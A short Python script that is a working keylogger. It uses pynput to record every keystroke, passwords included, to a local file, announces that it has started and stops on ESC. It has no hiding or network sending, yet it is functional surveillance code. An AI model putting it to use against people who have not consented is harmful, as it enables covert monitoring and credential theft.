from pynput import keyboard

log_file = "key_log.txt"

def write_to_file(key):
    with open(log_file, "a") as file:
        try:
            file.write(key.char)
        except AttributeError:
            # Handle special keys
            if key == keyboard.Key.space:
                file.write(" ")
            elif key == keyboard.Key.enter:
                file.write("\n")
            else:
                file.write(f"[{key}]")

def on_press(key):
    write_to_file(key)

def on_release(key):
    # Stop keylogger when ESC is pressed
    if key == keyboard.Key.esc:
        print("Keylogger stopped.")
        return False

def main():
    print("Keylogger started... Press ESC to stop.")

    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()

if __name__ == "__main__":
    main()